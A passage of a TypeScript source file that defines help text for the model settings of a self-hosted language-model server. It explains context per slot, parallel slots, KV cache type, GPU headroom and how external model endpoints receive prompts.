    range: {
      unit: 'requests per minute',
      typical: '30 to 120',
      low: 'Minimum 1: browsing stalls after every click or two.',
      high: 'Hugging Face may rate-limit or block the server\'s address.',
    },
  },
  'settings.models.default_ctx_per_slot': {
    title: 'Suggested context per slot',
    summary: 'Context per slot the library gives a new model and uses to judge whether it fits.',
    details: 'Capped at the model\'s trained context. Only new models get it; existing entries keep their own `ctx_per_slot`.',
    when: 'Raise it if most of your use is coding agents with long contexts; lower it on small GPUs.',
    risk: 'safe',
    recommended: '32768.',
    range: {
      unit: 'tokens',
      typical: '16384 to 65536',
      low: 'Minimum 256. New models get too little context for chat with tools.',
      high: 'Fewer models fit your GPUs, and the library suggests CPU offload more often.',
    },
    related: [{ label: 'Per model', setting: 'models.llm.*.ctx_per_slot' }],
  },
  'settings.models.default_parallel': {
    title: 'Suggested parallel slots',
    summary: 'Slots per replica the library gives a new model and uses to judge whether it fits.',
    details: 'Each slot needs its own context memory, so more slots mean fewer models fit. Existing entries keep their own `parallel`.',
    when: 'Lower it on a server with one or two users; raise it for many concurrent agent sessions.',
    risk: 'safe',
    recommended: '4.',
    range: {
      unit: 'slots per replica',
      typical: '1 to 8',
      low: 'Minimum 1: new models serve one request at a time.',
      high: 'Maximum 64. Fewer models fit and the library suggests smaller quantizations.',
    },
    related: [{ label: 'Per model', setting: 'models.llm.*.parallel' }],
  },
  'settings.models.default_kv_type': {
    title: 'Suggested KV cache type',
    summary: 'KV cache type the library gives a new model (`kv_cache_type`) and uses to judge whether it fits.',
    details: '`f16`, the default (and the default of every model entry), is full quality and full speed. `q8_0` halves the context memory with little effect on answers, but generation is slower on some older cards (about 45% on a V100, measured). Existing entries keep their own type.',
    when: 'Choose `q8_0` if memory is short and you accept slower generation, for example when most new models are long-context entries.',
    risk: 'safe',
    recommended: '`f16`: full speed. The fit check then needs more memory, so it may suggest a smaller quantization or context.',
    related: [{ label: 'Per model', setting: 'models.llm.*.kv_cache_type' }],
  },
  'settings.models.gpu_reserve_mb': {
    title: 'GPU headroom for fit checks',
    summary: 'VRAM the library keeps free on every GPU when it judges whether a model fits, in MiB.',
    details: 'Only the fit check and the suggestions on the Models page use it; the scheduler does not. It leaves room for the CUDA runtime and small allocations an estimate misses.',
    when: 'Raise it if models the library said would fit run out of memory.',
    risk: 'safe',
    recommended: '512 MiB.',
    range: {
      unit: 'MiB',
      typical: '512 to 2048',
      low: '0: the library may suggest settings that fill the card to the last byte and fail to load.',
      high: 'The library calls models too big that would have fit.',
    },
  },
};

export const MODELS_SECTIONS: Readonly<Record<string, SectionHelp>> = {
  models: {
    intro:
      'This is where the language models live: which GGUF files the server runs with llama-server, which outside servers it forwards to, how much GPU and RAM each one may take, and the rules of the model library (downloads, uploads, server folders). Most fields are performance tuning; a few decide what the server runs and where your users\' prompts go.',
    points: [
      '`binary`, `extra_args` and `settings.llm.binary` are command lines the server runs as its own user: treat changes like installing software.',
      'An external model\'s `url` receives every prompt sent to that model, and `api_key_secret` sends a file from `secrets/` there: only point them at servers you trust.',
      '`vram_mb`, `host_ram_mb` and `cache_ram_mb` are what the scheduler plans with: wrong values mean out-of-memory loads or models that never fit.',
      'Context per slot, parallel slots and the KV cache type together decide how much GPU memory a model needs; the Models page checks the fit for you.',
      'Only the default model stays loaded; every other model loads on its first request and unloads after its idle time.',
    ],
  },
};
